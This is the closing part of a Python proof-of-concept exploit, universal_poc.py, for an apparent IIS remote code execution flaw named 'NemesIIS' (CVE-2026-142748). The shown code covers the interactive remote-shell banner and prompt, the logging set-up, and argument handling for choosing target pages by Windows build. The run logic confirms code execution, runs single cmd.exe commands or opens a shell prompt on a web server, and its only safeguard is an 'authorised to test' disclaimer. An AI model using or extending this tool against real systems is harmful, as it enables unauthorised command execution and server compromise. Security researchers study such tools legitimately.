    r"| |\  | |___| |  | | |___ ___) || | | | ___) |",
    r"|_| \_|_____|_|  |_|_____|____/|___|___|____/ ",
)
ART_EDGE: Rgb = (96, 36, 176)                           # the letters shade from edge to middle and back
ART_MIDDLE: Rgb = (200, 76, 204)
BOX_INNER = 49
BOX_BORDER: Rgb = (219, 229, 80)
NOTICE = "!!!  REMOTE SHELL ESTABLISHED  !!!"
NOTICE_COLOR: Rgb = (104, 228, 30)
HELP_HINT = "Type .help for local console controls."
HINT_COLOR: Rgb = (128, 128, 128)
PROMPT_NAME: Rgb = (201, 38, 206)
PROMPT_IIS: Rgb = (28, 223, 212)
PROMPT_HOST: Rgb = (118, 210, 72)
PROMPT_MARK: Rgb = (244, 248, 124)
LOCAL_CONTROLS = (                                      # handled by the prompt, never sent to the target
    (".help", "show this list"),
    (".info", "identity, working directory and target file of this session"),
    (".exit", "leave the prompt (also .quit, exit, quit)"),
)


class PromptUi:
    """Splash, prompt and local notes of the interactive mode. Plain text when colour is off."""

    def __init__(self, stream: TextIO, color: bool, truecolor: bool) -> None:
        self._stream = stream
        self._color = color
        self._truecolor = truecolor

    def _foreground(self, rgb: Rgb) -> str:
        if self._truecolor:
            return "38;2;%d;%d;%d" % rgb
        red, green, blue = (round(value / 255 * 5) for value in rgb)    # 6x6x6 cube of the 256-colour palette
        return "38;5;%d" % (16 + 36 * red + 6 * green + blue)

    def _paint(self, text: str, rgb: Rgb, bold: bool = False, guard: bool = False) -> str:
        if not self._color:
            return text
        start, end = f"\x1b[{'1;' if bold else ''}{self._foreground(rgb)}m", "\x1b[0m"
        if guard:                # readline counts every prompt character unless escapes are marked non-printing
            start, end = f"\x01{start}\x02", f"\x01{end}\x02"
        return f"{start}{text}{end}"

    def _art_row(self, row: str) -> str:
        if not self._color:
            return row.rstrip()
        last = len(row) - 1
        cells = []
        for column, char in enumerate(row):
            weight = 1 - abs(2 * column / last - 1)                     # 0 at both edges, 1 in the middle
            shade = tuple(round(a + (b - a) * weight) for a, b in zip(ART_EDGE, ART_MIDDLE))
            cells.append(char if char == " " else f"\x1b[{self._foreground(shade)}m{char}")
        return "".join(cells).rstrip() + "\x1b[0m"

    def show_splash(self) -> None:
        """Letters, notice box and hint, every line centred on the terminal."""
        width = terminal_width(self._stream)
        border = "+" + "-" * BOX_INNER + "+"
        notice = "|" + NOTICE.center(BOX_INNER - 1) + "|"               # one column short of the border, as in the demo

        def centred(columns: int, text: str) -> str:
            return " " * max(0, (width - columns) // 2) + text

        lines = [centred(len(ART[0]), self._art_row(row)) for row in ART]
        lines.append(centred(len(border), self._paint(border, BOX_BORDER)))
        lines.append(centred(len(notice), self._paint(notice, NOTICE_COLOR, bold=True)))
        lines.append(centred(len(border), self._paint(border, BOX_BORDER)))
        lines.append(centred(len(HELP_HINT), self._paint(HELP_HINT, HINT_COLOR)))
        self._stream.write("\n" + "\n".join(lines) + "\n\n")
        self._stream.flush()

    def show_notes(self, notes: Iterable[str]) -> None:
        for note in notes:
            self._stream.write(self._paint("  " + note, HINT_COLOR) + "\n")
        self._stream.flush()

    def prompt(self, plain: bool, guard: bool) -> str:
        """Prompt text for input(). guard marks the escape sequences as non-printing for readline."""
        if plain or not self._color:
            return "nemesIIS@remote > "
        return (self._paint("nemes", PROMPT_NAME, True, guard) + self._paint("IIS", PROMPT_IIS, True, guard)
                + self._paint("@remote", PROMPT_HOST, False, guard) + " " + self._paint(">", PROMPT_MARK, True, guard)
                + " ")


def terminal_width(stream: TextIO) -> int:
    try:
        return os.get_terminal_size(stream.fileno()).columns
    except (AttributeError, ValueError, OSError):
        return shutil.get_terminal_size().columns


def truecolor_supported() -> bool:
    """24-bit colour: Windows consoles in VT mode, and terminals that announce it."""
    return os.name == "nt" or os.environ.get("COLORTERM", "").lower() in ("truecolor", "24bit")


def ansi_supported(stream: object) -> bool:
    """True when escape sequences will be interpreted on this stream (enables VT mode on Windows consoles)."""
    if "NO_COLOR" in os.environ or not getattr(stream, "isatty", lambda: False)():
        return False
    if os.name != "nt":
        return True
    try:
        import ctypes
        kernel32 = ctypes.windll.kernel32  # type: ignore[attr-defined]
        handle = kernel32.GetStdHandle(-12)            # STD_ERROR_HANDLE
        mode = ctypes.c_uint32()
        if not kernel32.GetConsoleMode(handle, ctypes.byref(mode)):
            return False
        vt_processing = 0x0004                         # ENABLE_VIRTUAL_TERMINAL_PROCESSING
        return bool(mode.value & vt_processing) or bool(kernel32.SetConsoleMode(handle, mode.value | vt_processing))
    except (AttributeError, OSError):
        return False


class ConsoleFormatter(logging.Formatter):
    """Status lines in the style of the public demo: a dim, bulleted line per step."""

    def __init__(self, color: bool, bullet: str) -> None:
        super().__init__()
        self._color = color
        self._bullet = bullet

    def format(self, record: logging.LogRecord) -> str:
        message = record.getMessage()
        if record.levelno >= logging.WARNING:
            line = f"  ! {message}"
            return f"\x1b[31m{line}\x1b[0m" if self._color else line
        line = f"  {self._bullet} {message}" if record.levelno == logging.INFO else f"    {message}"
        return f"\x1b[2m{line}\x1b[0m" if self._color else line


class JsonLinesFormatter(logging.Formatter):
    def format(self, record: logging.LogRecord) -> str:
        entry = {
            "ts": datetime.datetime.fromtimestamp(record.created, datetime.timezone.utc).isoformat(timespec="milliseconds"),
            "level": record.levelname,
            "message": record.getMessage(),
        }
        entry.update(getattr(record, "fields", {}))
        return json.dumps(entry, ensure_ascii=True)


def configure_logging(verbose: bool, color: bool, log_file: Optional[str]) -> None:
    LOG.setLevel(logging.DEBUG)
    encoding = (getattr(sys.stderr, "encoding", None) or "ascii")
    try:
        chr(0x2022).encode(encoding)
        bullet = chr(0x2022)
    except (UnicodeEncodeError, LookupError):
        bullet = "*"
    console = logging.StreamHandler(sys.stderr)
    console.setLevel(logging.DEBUG if verbose else logging.INFO)
    console.setFormatter(ConsoleFormatter(color, bullet))
    LOG.addHandler(console)
    if log_file:
        try:
            handler = logging.FileHandler(log_file, encoding="utf-8")
        except OSError as exc:
            raise PocError(f"cannot open log file: {exc}") from exc
        handler.setLevel(logging.DEBUG)
        handler.setFormatter(JsonLinesFormatter())
        LOG.addHandler(handler)


def parse_args(argv: Optional[Sequence[str]]) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        prog="universal_poc.py",
        description="CVE-2026-142748 (NemesIIS) proof of concept. For systems you are authorised to test.",
        epilog="Without -c or --check an interactive prompt is started. Each command is one GET request.",
    )
    parser.add_argument("url", nargs="?", help="application URL, e.g. https://iis.example.com/ or https://iis.example.com/app/")
    mode = parser.add_mutually_exclusive_group()
    mode.add_argument("-c", "--command", metavar="CMD", help="run one command through cmd.exe, print its output, exit")
    mode.add_argument("--check", action="store_true",
                      help="only prove code execution: the injected code prints a computed number, no process is started")
    mode.add_argument("--list-targets", action="store_true", help="print the built-in stock targets and exit")
    parser.add_argument("-t", "--target", action="append", metavar="PATH",
                        help="file on the application's volume that compiles as VB (C:\\dir\\page.aspx or dir/page.aspx); "
                             "repeatable, tried in order; default: built-in stock targets")
    parser.add_argument("--targets-file", metavar="FILE",
                        help="text file with one target path per line ('#' starts a comment); tried after any --target")
    parser.add_argument("-b", "--build", metavar="BUILD",
                        help="Windows build of the target (9600, 14393, 17763, 20348, 19045, 26100, 26200 or 2012r2, "
                             "2016, 2019, 2022, 2025, win10, win11, 24h2, 25h2): its stock targets are tried first. Default: guessed from the IIS Server "
                             "header (8.5 = 2012 R2; 10.0 = 2016 to 2025)")
    parser.add_argument("--only-build", action="store_true",
                        help="with --build: do not fall back to stock targets of other builds")
    parser.add_argument("--targets-db", metavar="FILE",
                        help="targets database from tools/build_targets_db.py; replaces the built-in stock list")
    parser.add_argument("--db-min-share", type=float, default=0.0, metavar="F",
                        help="with --targets-db: skip entries seen on fewer than this share of scanned hosts (0-1)")
    parser.add_argument("--include-stubs", action="store_true",
                        help="with --targets-db: also try 12-byte DCH store stubs (untested as targets)")
    parser.add_argument("--shape", choices=REQUEST_SHAPES, default=REQUEST_SHAPES[0],
                        help="request shape: 'query' (default; the discoverers' write-up: backslash parent "
                             "references from the query reduce Request.Path to the application root, fewer "
                             "URL segments) or 'path' (secondary; this analysis's original shape: dot "
                             "segments reduce Request.Path to /zz, about twice the URL segments)")
    parser.add_argument("--up", type=int, default=None, metavar="N",
                        help="number of '...' segments: at least the depth of the application directory plus one, "
                             f"more is harmless (default: as many as the {MAX_URL_SEGMENTS}-segment URL limit of IIS "
                             f"allows, at most {MAX_UP_LEVELS})")
    parser.add_argument("--timeout", type=float, default=DEFAULT_TIMEOUT, metavar="SEC",
                        help=f"per-request timeout; the first request compiles (default {DEFAULT_TIMEOUT:.0f})")
    parser.add_argument("-k", "--insecure", action="store_true", help="do not verify the TLS certificate")
    parser.add_argument("--proxy", metavar="URL", help="HTTP proxy, e.g. http://127.0.0.1:8080")
    parser.add_argument("--user-agent", default=DEFAULT_USER_AGENT, metavar="UA")
    parser.add_argument("--log-file", metavar="PATH", help="append one JSON line per request to this file")
    parser.add_argument("-v", "--verbose", action="store_true", help="show per-request status lines")
    parser.add_argument("--no-color", action="store_true", help="plain output (also honoured: NO_COLOR)")
    parser.add_argument("--no-banner", action="store_true", help="do not print the splash in interactive mode")
    args = parser.parse_args(argv)
    if not args.list_targets and not args.url:
        parser.error("url is required")
    if args.up is not None and args.up < 1:
        parser.error("--up must be at least 1")
    if args.only_build and not args.build:
        parser.error("--only-build needs --build")
    if args.timeout <= 0:
        parser.error("--timeout must be positive")
    return args


def run(args: argparse.Namespace, color: bool) -> int:
    if args.list_targets:
        for stock in STOCK_TARGETS:
            sys.stdout.write(f"[{stock.build}] {stock.path}\n    {stock.origin}; {stock.evidence}\n")
        return EXIT_OK
    endpoint = Endpoint.parse(args.url)
    transport = Transport(endpoint, args.timeout, not args.insecure, args.proxy, args.user_agent)
    session = Session(transport, endpoint, args.up, args.shape)
    candidates: List[str] = [normalize_target(t) for t in (args.target or [])]
    if args.targets_file:
        candidates += load_targets_file(args.targets_file)
    if not candidates:
        if args.build:
            builds: Tuple[int, ...] = (parse_build(args.build),)
        else:
            builds = fingerprint_builds(transport, endpoint)
            LOG.info("Build guess from Server header: %s", ", ".join(map(str, builds)) if builds else "none")
        if builds and all(b in NO_STOCK_TARGET_BUILDS for b in builds):
            LOG.warning("%s holds no usable store page; pass an application page with --target",
                        NO_STOCK_TARGET_BUILDS[builds[0]])
        if args.targets_db:
            candidates = load_targets_db(args.targets_db, builds, args.include_stubs, args.db_min_share)
        else:
            candidates = stock_candidates(builds or DEFAULT_BUILD_ORDER, args.only_build)
    candidates = list(dict.fromkeys(candidates))          # keep order, drop repeats
    if not candidates:
        raise PocError("no target to try")
    LOG.debug("%d candidate target(s)", len(candidates))

    if args.check:
        LOG.info("Checking %s ...", endpoint.origin + endpoint.base_path)
        if session.select_target(candidates, None) is None:
            LOG.error("Not confirmed: %s", session.last_failure)
            return EXIT_FAILED
        LOG.info("Vulnerable: injected code ran (target %s)", session.target)
        return EXIT_OK

    if args.command is not None:
        output = session.select_target(candidates, cmd_wrap(args.command))
        if output is None:
            LOG.error("Command not executed: %s", session.last_failure)
            return EXIT_FAILED
        sys.stdout.write(output if output.endswith("\n") or not output else output + "\n")
        return EXIT_OK

    ui = PromptUi(sys.stderr, color, truecolor_supported())
    return interactive_shell(session, candidates, ui, splash=not args.no_banner)


def main(argv: Optional[Sequence[str]] = None) -> int:
    args = parse_args(argv)
    for stream in (sys.stdout, sys.stderr):
        if hasattr(stream, "reconfigure"):
            stream.reconfigure(errors="replace")
    try:
        color = not args.no_color and ansi_supported(sys.stderr)
        configure_logging(args.verbose, color, args.log_file)
        return run(args, color)
    except TransportError as exc:
        LOG.error("Connection problem: %s", exc)
        return EXIT_ERROR
    except PocError as exc:
        LOG.error("%s", exc)
        return EXIT_ERROR
    except KeyboardInterrupt:
        sys.stderr.write("\n")
        return 130


if __name__ == "__main__":
    sys.exit(main())
